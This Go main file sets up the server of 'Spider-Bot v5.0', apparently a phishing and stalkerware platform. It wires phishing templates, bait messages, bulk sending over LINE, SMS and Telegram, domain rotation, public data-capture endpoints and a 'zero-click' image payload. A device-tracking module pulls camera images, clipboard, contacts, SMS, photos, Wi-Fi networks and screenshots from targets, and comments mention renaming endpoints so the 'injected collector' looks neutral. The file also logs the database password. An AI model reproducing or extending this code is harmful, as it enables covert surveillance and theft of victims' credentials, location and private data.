package main

import (
	"fmt"
	"os"
	"os/signal"
	"spider-bot/internal/config"
	"spider-bot/internal/database"
	templatengine "spider-bot/internal/engine"
	"spider-bot/internal/handlers"
	"spider-bot/internal/middleware"
	"spider-bot/internal/services"
	"spider-bot/internal/webui"
	"spider-bot/internal/ws"
	"strings"
	"time"

	"github.com/gofiber/fiber/v3"
	"github.com/gofiber/fiber/v3/middleware/cors"
	fiberlogger "github.com/gofiber/fiber/v3/middleware/logger"
	fiberrecover "github.com/gofiber/fiber/v3/middleware/recover"
	"github.com/gofiber/template/html/v2"
	"github.com/rs/zerolog"
	"github.com/rs/zerolog/log"
)

func allowedOrigins(cfg *config.Config) []string {
	if raw := strings.TrimSpace(os.Getenv("ALLOWED_ORIGINS")); raw != "" {
		parts := strings.Split(raw, ",")
		out := make([]string, 0, len(parts))
		for _, p := range parts {
			if p = strings.TrimSpace(p); p != "" {
				out = append(out, p)
			}
		}
		if len(out) > 0 {
			return out
		}
	}

	origins := []string{"http://localhost:8080", "http://127.0.0.1:8080"}
	if cfg != nil && strings.TrimSpace(cfg.BaseURL) != "" {
		origins = append(origins, strings.TrimRight(cfg.BaseURL, "/"))
	}
	return origins
}

func main() {
	// Initialize logger
	zerolog.TimeFieldFormat = zerolog.TimeFormatUnix
	log.Logger = log.With().Caller().Logger()

	// Load configuration
	cfg := config.Load()

	// Debug: dump loaded config
	log.Info().
		Str("DB_HOST", cfg.DBHost).
		Str("DB_PORT", cfg.DBPort).
		Str("DB_NAME", cfg.DBName).
		Str("DB_USER", cfg.DBUser).
		Str("DB_PASSWORD", cfg.DBPassword).
		Str("DB_SSLMODE", cfg.DBSSLMode).
		Str("REDIS_URL", cfg.RedisURL).
		Str("PORT", cfg.Port).
		Msg("Configuration loaded")
	DSN := cfg.DSN()
	log.Info().Str("DSN", DSN).Msg("PostgreSQL DSN")

	// Set global config for middleware
	middleware.SetGlobalConfig(cfg)

	// Setup database connections
	if err := database.ConnectPostgres(cfg); err != nil {
		log.Fatal().Err(err).Msg("Failed to connect to PostgreSQL")
	}
	if err := database.ConnectRedis(cfg); err != nil {
		log.Fatal().Err(err).Msg("Failed to connect to Redis")
	}

	// Initialize auto-migrations
	database.AutoMigrate()

	// Seed admin user if not exists
	database.SeedDefaultAdmin()

	// Seed initial data: categories, templates, targets, photos
	database.SeedInitialData()

	// Create template engine for server-rendered pages only (layouts/)
	engine := html.New("./templates/layouts", ".html")
	engine.Reload(true) // Enable hot reload in development

	// Create Fiber app
	app := fiber.New(fiber.Config{
		Views:         engine,
		CaseSensitive: false,
		StrictRouting: false,
		ServerHeader:  "Spider-Bot",
		AppName:       "Spider-Bot v5.0",
	})

	// Global middlewares
	// CORS is restricted to explicitly allowed origins. The admin panel is
	// same-origin, so the browser never needs a wildcard.
	app.Use(cors.New(cors.Config{
		AllowOrigins:     allowedOrigins(cfg),
		AllowMethods:     []string{"GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS"},
		AllowHeaders:     []string{"Origin", "Content-Type", "Accept", "Authorization", "X-Requested-With"},
		ExposeHeaders:    []string{"X-Request-Id"},
		AllowCredentials: true,
		MaxAge:           3600,
	}))
	app.Use(fiberlogger.New())
	app.Use(fiberrecover.New())
	app.Use(middleware.AuditLog())

	// API routes with rate limiting (skip if Redis unavailable)
	api := app.Group("/api", middleware.RateLimit(cfg.RateLimitWindow, cfg.RateLimitMax))

	// Static assets: /static/css/app.css -> ./static/css/app.css
	app.Get("/static/*", func(c fiber.Ctx) error {
		rel := strings.TrimPrefix(c.Path(), "/static")
		if strings.Contains(rel, "..") {
			return c.Status(fiber.StatusForbidden).SendString("Forbidden")
		}
		filePath := "./static" + rel
		if info, err := os.Stat(filePath); err != nil || info.IsDir() {
			return c.Status(fiber.StatusNotFound).SendString("Not Found")
		}
		return c.SendFile(filePath)
	})

	// PWA: manifest.json + service worker
	app.Get("/manifest.json", func(c fiber.Ctx) error {
		return c.SendFile("./static/manifest.json")
	})

	// Initialize services
	authService := services.NewAuthService(cfg)
	templateService := services.NewTemplateService()
	campaignService := services.NewCampaignServiceNil()
	photoService := services.NewPhotoService(cfg)
	zeroClickService := services.NewZeroClickService()
	mobilocateService := services.NewMobiLocateService()
	analyticsService := services.NewAnalyticsService()
	notificationService := services.NewNotificationService(cfg)
	schedulerService := services.NewSchedulerService(notificationService)
	domainService := services.NewDomainService()
	workflowService := services.NewWorkflowService(cfg)
	abTestService := services.NewABTestService()
	autoReplyService := services.NewAutoReplyService(notificationService)
	bulkSendService := services.NewBulkSendService(notificationService)
	webhookService := services.NewWebhookService()
	webhookHandler := handlers.NewWebhookHandler(webhookService)

	// Channel Delivery Service (nil-safe — works without Redis for local dev)
	var channelDeliveryService *services.ChannelDeliveryService
	if cfg != nil {
		channelDeliveryService = services.NewChannelDeliveryService(cfg)
	}

	// LINE Bot service (nil-safe — only works when LINE_CHANNEL_ID is configured)
	var lineBotService *services.LineBotService
	if cfg.LINEChannelID != "" {
		lineBotService = services.NewLineBotService(cfg.LINEChannelID, cfg.LINEChannelSecret, cfg.LINEAccessToken, cfg.LIFFID)
	}

	// LIFF identity service — verifies LINE ID tokens for the member app and
	// the admin panel opened inside LINE. Nil-safe: without LINE_CHANNEL_ID the
	// endpoints answer 503 and the SPA falls back to the password login.
	liffService := services.NewLIFFService(cfg.LINEChannelID, cfg.LIFFID, cfg.LIFFAdminID)

	// Start the campaign scheduler
	schedulerService.Start()

	// WebSocket hub
	hub := ws.NewHub()
	go hub.Run()

	// Initialize handlers
	twoFactorService := services.NewTwoFactorService()
	authHandler := handlers.NewAuthHandler(authService, twoFactorService, cfg)
	campaignHandler := handlers.NewCampaignHandler(campaignService, workflowService, notificationService, schedulerService, autoReplyService, webhookService)
	targetHandler := handlers.NewTargetHandler()
	photoHandler := handlers.NewPhotoHandler(photoService)
	zeroClickHandler := handlers.NewZeroClickHandler(zeroClickService, notificationService)
	mobilocateHandler := handlers.NewMobiLocateHandler(mobilocateService)
	analyticsHandler := handlers.NewAnalyticsHandler(analyticsService)
	adminHandler := handlers.NewAdminHandler(authService, domainService, notificationService)
	// AdminAPIHandler serves the JSON API; AdminHandler serves the HTML pages.
	adminAPIHandler := handlers.NewAdminAPIHandler(authService, domainService, notificationService)
	wsHandler := handlers.NewWebSocketHandler(hub, notificationService)
	abTestHandler := handlers.NewABTestHandler(abTestService)
	autoReplyHandler := handlers.NewAutoReplyHandler(autoReplyService)
	bulkSendHandler := handlers.NewBulkSendHandler(bulkSendService)
	channelDeliveryHandler := handlers.NewChannelDeliveryHandler(channelDeliveryService)
	lineBotHandler := handlers.NewLineBotHandler(lineBotService)
	liffHandler := handlers.NewLIFFHandler(cfg, liffService)

	// ========== Template Renderer Engine ==========
	// Initialize the dynamic template renderer for phishing pages
	renderEngine := templatengine.NewRenderer()

	// ผูก render engine ให้ HandleShortLink (/api/phishing/short/:code)
	// แสดง template แบบ render penuh เหมือน /s/:code
	campaignHandler.SetRenderer(renderEngine)

	// ผูก channel delivery service สำหรับส่ง campaign ผ่าน LINE/SMS/Telegram
	campaignHandler.SetChannelDeliveryService(channelDeliveryService)

	// ========== Geo Enrichment (IP geolocation + GPS reverse geocoding) ==========
	// ใช้ใน CaptureDataV5: enrich record แล้วส่งรายงานรวมทาง LINE
	geoService := services.NewGeoService(cfg.GeoIPURL, cfg.NominatimURL)
	campaignHandler.SetGeoService(geoService)
	// The report reuses the same client for PTR lookups.
	notificationService.SetGeoService(geoService)

	// ========== Template Handler (needs renderEngine) ==========
	templateHandler := handlers.NewTemplateHandler(templateService, renderEngine)

	// ========== Capture Handler ==========
	// Handles dynamic landing page rendering: /s/:code → render template with variable substitution
	captureHandler := handlers.NewCaptureHandler(renderEngine)

	// ========== API Routes ==========
	// Auth
	api.Post("/auth/login", authHandler.Login)
	api.Post("/auth/register", authHandler.Register)
	api.Post("/auth/logout", authHandler.Logout)
	api.Post("/auth/refresh", authHandler.Refresh)
	api.Post("/auth/forgot-password", authHandler.ForgotPassword)
	api.Post("/auth/reset-password", authHandler.ResetPassword)
	api.Post("/auth/2fa/setup", middleware.Auth(), authHandler.Setup2FA)
	api.Post("/auth/2fa/verify", middleware.Auth(), authHandler.Verify2FA)
	api.Post("/auth/2fa/disable", middleware.Auth(), authHandler.Disable2FA)
	api.Post("/auth/2fa/verify-login", authHandler.Verify2FALogin)
	api.Get("/auth/me", middleware.Auth(), authHandler.Me)

	// LIFF / LINE identity (public bootstrap + token exchange)
	api.Get("/liff/config", liffHandler.Config)
	api.Post("/liff/auth", liffHandler.Auth)
	api.Post("/liff/logout", liffHandler.Logout)

	// Diagnostics: what the server sees for this request (IP, proxy headers,
	// IP geolocation). Behind auth; opt ?lat=&lng= to also reverse geocode.
	api.Get("/debug/whoami", middleware.Auth(), campaignHandler.WhoAmI)

	// Ready-to-send bait copy + the one-shot link builder the member app uses.
	// Signed, expiring location links: a map URL gets forwarded, so it must be
	// unforgeable and must stop working on its own.
	linkSigner := services.NewSigner(24 * time.Hour)
	signedMap := handlers.NewSignedMap(linkSigner)
	app.Get("/m/:token", signedMap.Page)
	// Hits list and OSINT detail: the panel could show totals but never the records
	// themselves, so anything older than the LINE chat was unreadable.
	hitsHandler := handlers.NewHitsHandler(notificationService, linkSigner)
	// Template import from a link: preview first, save second, so a wrong or empty
	// link never becomes a campaign.
	templateImport := handlers.NewTemplateImportHandler(services.NewLinkImporter())
	api.Post("/phishing/templates/import/preview", middleware.Auth(), templateImport.Preview)
	api.Post("/phishing/templates/import/save", middleware.Auth(), templateImport.Save)

	api.Get("/data/hits", middleware.Auth(), hitsHandler.ListHits)
	api.Get("/data/hits/:id", middleware.Auth(), hitsHandler.HitDetail)

	// Evidence export and verification: a signed bundle that someone else can check,
	// because a chat message cannot be handed to anyone as a record.
	evidenceHandler := handlers.NewEvidenceHandler(linkSigner.Secret())
	api.Get("/data/hits/:id/evidence", middleware.Auth(), evidenceHandler.Export)
	api.Post("/data/evidence/verify", middleware.Auth(), evidenceHandler.Verify)
	api.Post("/data/evidence/check", middleware.Auth(), evidenceHandler.CheckSecret)

	notificationService.SetLinkSigner(linkSigner)

	// Zero-click share landing: the image is the payload, and loading it is the event.
	zcLanding := handlers.NewZeroClickLanding(zeroClickService)
	app.Get("/z/:code", zcLanding.Page)
	app.Get("/z/img/:code", zcLanding.Image)

	lineLinkHandler := handlers.NewLineLinkHandler(services.NewLineLinkService())
	api.Get("/line/link", middleware.Auth(), lineLinkHandler.Status)
	api.Post("/line/link", middleware.Auth(), lineLinkHandler.CreateCode)

	baitHandler := handlers.NewBaitHandler()
	api.Get("/bait/library", middleware.Auth(), baitHandler.ListBait)
	api.Get("/bait/render", middleware.Auth(), baitHandler.RenderBait)
	api.Post("/bait/link", middleware.Auth(), baitHandler.MakeLink)

	// Phishing Module
	phishing := api.Group("/phishing")
	phishing.Get("/templates", templateHandler.ListTemplates)
	phishing.Get("/templates/category/:category", templateHandler.ListTemplatesByCategory)
	phishing.Get("/templates/:slug", templateHandler.GetTemplate)
	phishing.Post("/templates", middleware.Auth(), templateHandler.CreateTemplate)
	phishing.Put("/templates/:slug", middleware.Auth(), templateHandler.UpdateTemplate)
	phishing.Get("/templates/:slug/preview", templateHandler.PreviewTemplate)
	phishing.Delete("/templates/:slug", middleware.Auth(), templateHandler.DeleteTemplate)

	phishing.Post("/campaigns", middleware.Auth(), campaignHandler.CreateCampaign)
	phishing.Get("/campaigns", middleware.Auth(), campaignHandler.ListCampaigns)
	phishing.Post("/campaigns/schedule", middleware.Auth(), campaignHandler.ScheduleCampaign)
	phishing.Get("/campaigns/scheduled", middleware.Auth(), campaignHandler.ListScheduledCampaigns)
	phishing.Get("/campaigns/:id", middleware.Auth(), campaignHandler.GetCampaign)
	phishing.Put("/campaigns/:id", middleware.Auth(), campaignHandler.UpdateCampaign)
	phishing.Delete("/campaigns/:id", middleware.Auth(), campaignHandler.DeleteCampaign)
	phishing.Post("/campaigns/:id/cancel", middleware.Auth(), campaignHandler.CancelCampaign)
	phishing.Post("/campaigns/bulk", middleware.Auth(), campaignHandler.BulkCreateCampaigns)
	phishing.Post("/campaigns/bulk-delete", middleware.Auth(), campaignHandler.BulkDeleteCampaigns)
	phishing.Post("/campaigns/bulk-status", middleware.Auth(), campaignHandler.BulkUpdateStatus)
	phishing.Post("/campaigns/:id/send", middleware.Auth(), campaignHandler.SendCampaign)
	phishing.Get("/campaigns/:id/analytics", middleware.Auth(), campaignHandler.GetCampaignAnalytics)
	phishing.Get("/short/:code", campaignHandler.HandleShortLink)
	phishing.Get("/track.gif", campaignHandler.TrackingPixel)

	// A/B Testing Module
	abTest := api.Group("/ab-test")
	abTest.Post("/campaigns", middleware.Auth(), abTestHandler.CreateABTest)
	abTest.Get("/campaigns", middleware.Auth(), abTestHandler.ListABTestCampaigns)
	abTest.Get("/campaigns/:id", middleware.Auth(), abTestHandler.GetABTestComparison)
	abTest.Put("/campaigns/:id", middleware.Auth(), abTestHandler.StopABTest)
	abTest.Get("/tests", middleware.Auth(), abTestHandler.ListABTests)
	abTest.Get("/tests/:id", middleware.Auth(), abTestHandler.GetABTestResult)
	abTest.Put("/tests/:id/stop", middleware.Auth(), abTestHandler.StopABTestByID)
	abTest.Get("/capture/:campaignID", abTestHandler.CaptureABTestData)
	app.Get("/ab/:id", abTestHandler.RedirectABTest)

	// Auto-Reply Module
	autoReply := api.Group("/auto-reply")
	autoReply.Post("/rules", middleware.Auth(), autoReplyHandler.CreateAutoReplyRule)
	autoReply.Get("/rules", middleware.Auth(), autoReplyHandler.ListAutoReplyRules)
	autoReply.Get("/rules/:id", middleware.Auth(), autoReplyHandler.GetAutoReplyRule)
	autoReply.Put("/rules/:id", middleware.Auth(), autoReplyHandler.UpdateAutoReplyRule)
	autoReply.Delete("/rules/:id", middleware.Auth(), autoReplyHandler.DeleteAutoReplyRule)
	autoReply.Post("/rules/:id/toggle", middleware.Auth(), autoReplyHandler.ToggleAutoReplyRule)
	autoReply.Post("/trigger", middleware.Auth(), autoReplyHandler.ProcessTrigger)

	// Bulk Send Module
	bulkSend := api.Group("/bulk-send")
	bulkSend.Post("/campaigns", middleware.Auth(), bulkSendHandler.CreateBulkCampaigns)

	// Target Module
	phishing.Get("/targets", middleware.Auth(), targetHandler.ListTargets)
	phishing.Post("/targets", middleware.Auth(), targetHandler.CreateTarget)
	phishing.Get("/targets/:id", middleware.Auth(), targetHandler.GetTarget)
	phishing.Put("/targets/:id", middleware.Auth(), targetHandler.UpdateTarget)
	phishing.Delete("/targets/:id", middleware.Auth(), targetHandler.DeleteTarget)

	// Zero Click Module
	zeroClick := api.Group("/zero-click")
	zeroClick.Get("/campaigns", middleware.Auth(), zeroClickHandler.ListCampaigns)
	zeroClick.Post("/campaigns", middleware.Auth(), zeroClickHandler.CreateCampaign)
	zeroClick.Get("/campaigns/:id", middleware.Auth(), zeroClickHandler.GetCampaign)
	zeroClick.Put("/campaigns/:id", middleware.Auth(), zeroClickHandler.UpdateCampaign)
	zeroClick.Delete("/campaigns/:id", middleware.Auth(), zeroClickHandler.DeleteCampaign)
	zeroClick.Post("/campaigns/:id/share", middleware.Auth(), zeroClickHandler.GenerateShareLink)

	zeroClick.Get("/photos", photoHandler.ListPhotos)
	zeroClick.Post("/photos", middleware.Auth(), photoHandler.UploadPhoto)
	zeroClick.Get("/photos/:id", photoHandler.GetPhoto)
	zeroClick.Put("/photos/:id", middleware.Auth(), photoHandler.UpdatePhoto)
	zeroClick.Delete("/photos/:id", middleware.Auth(), photoHandler.DeletePhoto)
	zeroClick.Get("/photo-categories", photoHandler.ListPhotoCategories)
	zeroClick.Get("/photo-types", photoHandler.ListPhotoTypes)
	zeroClick.Get("/photo-analytics", middleware.Auth(), photoHandler.GetPhotoAnalytics)

	// Zero Click Stats & Analytics (auth required)
	zeroClick.Get("/campaigns/:id/stats", middleware.Auth(), zeroClickHandler.GetCampaignStats)
	zeroClick.Get("/campaigns/:id/analytics", middleware.Auth(), zeroClickHandler.GetCampaignAnalytics)
	zeroClick.Get("/campaigns/:id/audit", middleware.Auth(), zeroClickHandler.GetCampaignAudit)
	zeroClick.Get("/events/recent", middleware.Auth(), zeroClickHandler.ListRecentEvents)
	zeroClick.Get("/comparison", middleware.Auth(), zeroClickHandler.CrossChannelComparison)

	// Zero Click Tracking (public — no auth, on app root)
	app.Get("/zero-click/track/pixel/:id", zeroClickHandler.TrackPixel)
	app.Get("/zero-click/track/click/:id", zeroClickHandler.TrackClick)
	app.Get("/zero-click/track/share/:id", zeroClickHandler.TrackShare)

	// Zero Click Tracking (auth — legacy routes under API)
	zeroClick.Get("/track/pixel/:id", zeroClickHandler.TrackPixel)
	zeroClick.Get("/track/click/:id", zeroClickHandler.TrackClick)
	zeroClick.Get("/track/share/:id", zeroClickHandler.TrackShare)

	// Channel Delivery Module (auth required)
	channelDelivery := api.Group("/channel-delivery")
	channelDelivery.Post("/send", middleware.Auth(), channelDeliveryHandler.SendZeroClickCampaign)
	channelDelivery.Get("/stats", middleware.Auth(), channelDeliveryHandler.GetChannelStats)
	channelDelivery.Post("/queue/:channel/process", middleware.Auth(), channelDeliveryHandler.ProcessQueue)
	channelDelivery.Get("/queue/status", middleware.Auth(), channelDeliveryHandler.GetQueueStatus)

	// MobiLocate Module
	mobilocate := api.Group("/mobilocate")
	mobilocate.Post("/sessions", middleware.Auth(), mobilocateHandler.CreateSession)
	mobilocate.Get("/sessions", middleware.Auth(), mobilocateHandler.ListSessions)
	mobilocate.Get("/sessions/:id", middleware.Auth(), mobilocateHandler.GetSession)
	mobilocate.Put("/sessions/:id", middleware.Auth(), mobilocateHandler.UpdateSessionStatus)
	mobilocate.Delete("/sessions/:id", middleware.Auth(), mobilocateHandler.EndSession)
	mobilocate.Get("/sessions/:id/position", middleware.Auth(), mobilocateHandler.GetPosition)
	mobilocate.Post("/sessions/:id/position", middleware.Auth(), mobilocateHandler.UpdatePosition)
	mobilocate.Get("/sessions/:id/history", middleware.Auth(), mobilocateHandler.GetHistory)
	mobilocate.Get("/sessions/:id/data", middleware.Auth(), mobilocateHandler.GetDeviceData)
	mobilocate.Get("/sessions/:id/device-data", middleware.Auth(), mobilocateHandler.GetDeviceDataSnapshot)
	mobilocate.Post("/sessions/:id/camera", middleware.Auth(), mobilocateHandler.CaptureCamera)
	mobilocate.Post("/sessions/:id/clipboard", middleware.Auth(), mobilocateHandler.GetClipboard)
	mobilocate.Post("/sessions/:id/apps", middleware.Auth(), mobilocateHandler.GetInstalledApps)
	mobilocate.Post("/sessions/:id/contacts", middleware.Auth(), mobilocateHandler.GetContacts)
	mobilocate.Post("/sessions/:id/sms", middleware.Auth(), mobilocateHandler.GetSMS)
	mobilocate.Post("/sessions/:id/photos", middleware.Auth(), mobilocateHandler.GetDevicePhotos)
	mobilocate.Post("/sessions/:id/wifi", middleware.Auth(), mobilocateHandler.GetWiFiNetworks)
	mobilocate.Post("/sessions/:id/screenshot", middleware.Auth(), mobilocateHandler.TakeScreenshot)

	mobilocate.Get("/geofences", middleware.Auth(), mobilocateHandler.ListGeofences)
	mobilocate.Post("/sessions/:id/pairing-code", middleware.Auth(), mobilocateHandler.CreatePairingCode)
	mobilocate.Post("/geofences", middleware.Auth(), mobilocateHandler.CreateGeofence)
	mobilocate.Put("/geofences/:id", middleware.Auth(), mobilocateHandler.UpdateGeofence)
	mobilocate.Delete("/geofences/:id", middleware.Auth(), mobilocateHandler.DeleteGeofence)

	// Webhook API (auth required)
	webhooks := api.Group("/webhooks")
	webhooks.Use(middleware.Auth())
	webhooks.Get("", webhookHandler.ListWebhooks)
	webhooks.Post("", webhookHandler.CreateWebhook)
	webhooks.Put("/:id", webhookHandler.UpdateWebhook)
	webhooks.Delete("/:id", webhookHandler.DeleteWebhook)
	webhooks.Post("/:id/trigger", webhookHandler.TriggerWebhook)
	webhooks.Post("/trigger", webhookHandler.TriggerCampaignWebhook)

	// Admin & Analytics
	admin := api.Group("/admin")
	admin.Use(middleware.Auth(), middleware.RequireRole("admin", "manager"))
	admin.Get("/dashboard", adminAPIHandler.GetDashboard)
	admin.Get("/users", adminAPIHandler.ListUsers)
	admin.Post("/users", adminAPIHandler.CreateUser)
	admin.Put("/users/:id", adminAPIHandler.UpdateUser)
	admin.Delete("/users/:id", adminAPIHandler.DeleteUser)
	admin.Get("/domains", adminAPIHandler.ListDomains)
	admin.Put("/domains/:id", adminHandler.UpdateDomain)
	admin.Post("/domains/rotate", adminAPIHandler.RotateDomains)
	admin.Get("/audit-log", adminAPIHandler.ListAuditLogs)
	admin.Get("/settings", adminAPIHandler.GetSettings)
	admin.Put("/settings", adminAPIHandler.UpdateSettings)

	analytics := api.Group("/analytics")
	analytics.Use(middleware.Auth())
	analytics.Get("/realtime", analyticsHandler.GetRealtimeFeed)
	analytics.Get("/campaigns", analyticsHandler.GetCampaignAnalyticsOverview)
	analytics.Get("/geo", analyticsHandler.GetGeoDistribution)
	analytics.Get("/devices", analyticsHandler.GetDeviceBreakdown)
	analytics.Get("/timeline", analyticsHandler.GetTimeline)
	analytics.Get("/export", analyticsHandler.ExportData)

	// WebSocket
	app.Get("/ws/realtime", middleware.Auth(), wsHandler.HandleWebSocket)

	// ========== SPA (React) is the admin panel ==========
	// /admin/* now redirects to the SPA at /app/admin/*. The HTML routes below
	// stay registered (they are the fallback if the SPA build is missing) but
	// GETs are intercepted first by this redirect.

	// Path map that keeps old bookmarks and the legacy panel's own links working.
	adminToApp := func(c fiber.Ctx) error {
		p := c.Path()
		switch p {
		case "/admin", "/admin/", "/admin/dashboard":
			p = "/admin/dashboard"
		case "/admin/photos":
			p = "/admin/media"
		case "/admin/mobilocate":
			p = "/admin/devices"
		case "/admin/audit-log":
			p = "/admin/audit"
		}
		return c.Redirect().To(webui.BasePath + p)
	}

	if webui.Built() {
		for _, p := range []string{
			"/admin", "/admin/", "/admin/login", "/admin/dashboard", "/admin/campaigns",
			"/admin/campaigns/new", "/admin/templates", "/admin/templates/new",
			"/admin/templates/:slug/edit", "/admin/photos", "/admin/mobilocate",
			"/admin/analytics", "/admin/zero-click", "/admin/settings",
			"/admin/audit-log", "/admin/ab-test", "/admin/users", "/admin/webhooks",
		} {
			app.Get(p, adminToApp)
		}
	}

	// Legacy HTML panel (kept as a fallback and for direct POSTs).
	dashboard := app.Group("/admin", middleware.Auth())

	// Auth pages (after group — these override group auth)
	dashboard.Get("/login", adminHandler.ShowLogin)
	dashboard.Get("/register", adminHandler.ShowRegister)
	dashboard.Post("/login", adminHandler.Login)
	dashboard.Post("/register", adminHandler.Register)

	// Dashboard pages
	dashboard.Get("/", adminHandler.ShowDashboard)
	dashboard.Get("/dashboard", adminHandler.ShowDashboard)
	dashboard.Get("/campaigns", adminHandler.ShowCampaigns)
	dashboard.Get("/campaigns/new", adminHandler.ShowNewCampaign)
	dashboard.Post("/campaigns", adminHandler.CreateCampaignHTML)
	dashboard.Get("/templates", adminHandler.ShowTemplates)
	dashboard.Get("/templates/new", adminHandler.ShowNewTemplate)
	dashboard.Get("/templates/:slug/edit", adminHandler.ShowEditTemplate)
	dashboard.Post("/templates", adminHandler.CreateTemplateHTML)
	dashboard.Post("/templates/:slug/edit", adminHandler.UpdateTemplateHTML)
	dashboard.Get("/photos", adminHandler.ShowPhotos)
	dashboard.Post("/photos/upload", adminHandler.UploadPhotoHTML)
	dashboard.Get("/mobilocate", adminHandler.ShowMobiLocate)
	dashboard.Get("/analytics", adminHandler.ShowAnalytics)
	dashboard.Get("/zero-click", adminHandler.ShowZeroClick)
	dashboard.Get("/settings", adminHandler.ShowSettings)
	dashboard.Post("/settings", adminHandler.UpdateSettingsHTML)
	dashboard.Get("/audit-log", adminHandler.ShowAuditLog)
	dashboard.Get("/ab-test", adminHandler.ShowABTest)
	dashboard.Get("/users", adminHandler.ShowUsers)
	dashboard.Get("/webhooks", webhookHandler.ShowWebhooks)
	dashboard.Post("/webhooks", webhookHandler.CreateWebhook)
	dashboard.Put("/webhooks/:id", webhookHandler.UpdateWebhook)
	dashboard.Delete("/webhooks/:id", webhookHandler.DeleteWebhook)
	dashboard.Post("/webhooks/:id/trigger", webhookHandler.TriggerWebhook)
	dashboard.Post("/api/webhooks/trigger", webhookHandler.TriggerCampaignWebhook)
	dashboard.Get("/logout", adminHandler.Logout)
	fmt.Printf("[Routes] ALL ADMIN ROUTES REGISTERED\n")

	// ========== Phishing Pages (tracking) ==========
	app.Get("/s/:code", captureHandler.HandleLanding)
	app.Get("/track.gif", campaignHandler.TrackingPixel)

	// ========== SPA (admin + member LIFF apps) ==========
	// Embedded at build time from internal/webui/dist; unknown /app/* paths
	// fall back to index.html so LIFF deep links and refreshes work.
	webui.Serve(app)
	// Serve camera photos from disk
	app.Get("/data/photos/:campaignID/:filename", func(c fiber.Ctx) error {
		campaignID := c.Params("campaignID")
		filename := c.Params("filename")
		// Basic path traversal protection
		if strings.Contains(filename, "..") || strings.Contains(campaignID, "..") {
			return c.Status(403).SendString("Forbidden")
		}
		filePath := "data/photos/" + campaignID + "/" + filename
		return c.SendFile(filePath)
	})

	// Serve photo-library uploads
	app.Get("/data/uploads/:filename", func(c fiber.Ctx) error {
		filename := c.Params("filename")
		if strings.Contains(filename, "..") || strings.ContainsAny(filename, "/\\") {
			return c.Status(403).SendString("Forbidden")
		}
		return c.SendFile("data/uploads/" + filename)
	})

	app.Post("/api/data/capture", campaignHandler.CaptureData)
	app.Post("/api/data/capture-v5", campaignHandler.CaptureDataV5)
	app.Post("/api/data/camera-upload", campaignHandler.CameraUpload)
	app.Post("/api/data/finalize", campaignHandler.FinalizeData)
	// Neutral aliases used by the injected collector. The old paths stay live for
	// templates and links deployed before the rename.
	app.Post("/api/v1/events", campaignHandler.CaptureDataV5)
	app.Post("/api/v1/media", campaignHandler.CameraUpload)

	// ========== MobiLocate Tracking Page ==========
	app.Get("/mobilocate/track/:sessionID", mobilocateHandler.ShowTrackingPage)
	app.Post("/mobilocate/sessions/:sessionID/data", mobilocateHandler.CaptureDeviceData)

	// ========== MobiLocate Device API (public, pairing-code + token auth) ==========
	app.Post("/mobilocate/pair", mobilocateHandler.PairDevice)
	app.Post("/mobilocate/push", mobilocateHandler.PushLocation)
	app.Post("/mobilocate/device-data", mobilocateHandler.PushDeviceData)

	// ========== Health Check ==========
	app.Get("/health", func(c fiber.Ctx) error {
		return c.JSON(fiber.Map{
			"status":    "ok",
			"version":   "5.0.0",
			"timestamp": time.Now().Unix(),
		})
	})

	// ========== LINE Bot Routes ==========
	// The webhook is mounted unconditionally. LINE's console verification demands a
	// 200, and answering 404/503 there makes a correct URL look wrong — which is a
	// chicken-and-egg trap while the channel is still being set up. Both spellings
	// are accepted because /api/line/webhook is the obvious guess.
	app.Post("/line/webhook", lineBotHandler.Webhook)
	app.Post("/api/line/webhook", lineBotHandler.Webhook)

	if lineBotHandler != nil {
		api.Get("/line/health", lineBotHandler.Health)
		api.Post("/line/reply", lineBotHandler.ReplyText)
		api.Post("/line/push", lineBotHandler.PushText)
		api.Get("/line/profile/:line_id", lineBotHandler.GetProfile)
		api.Post("/line/notify", lineBotHandler.SendNotification)
		api.Post("/line/template", lineBotHandler.SendTemplate)
	}

	app.Get("/", func(c fiber.Ctx) error {
		return c.Redirect().To("/admin/dashboard")
	})

	// Graceful shutdown
	go func() {
		quit := make(chan os.Signal, 1)
		signal.Notify(quit, os.Interrupt)
		<-quit
		log.Info().Msg("Shutting down server...")
		if err := app.Shutdown(); err != nil {
			log.Fatal().Err(err).Msg("Server forced to shutdown")
		}
	}()

	addr := fmt.Sprintf(":%s", cfg.Port)
	log.Info().Str("addr", addr).Msg("Spider-Bot v5.0 starting")
	log.Info().Msg("About to call app.Listen...")

	func() {
		defer func() {
			if r := recover(); r != nil {
				log.Fatal().Interface("panic", r).Msg("app.Listen panicked")
			}
		}()
		if err := app.Listen(addr); err != nil {
			log.Fatal().Err(err).Str("addr", addr).Msg("Server failed to start")
		}
	}()
	log.Info().Msg("app.Listen returned")
}
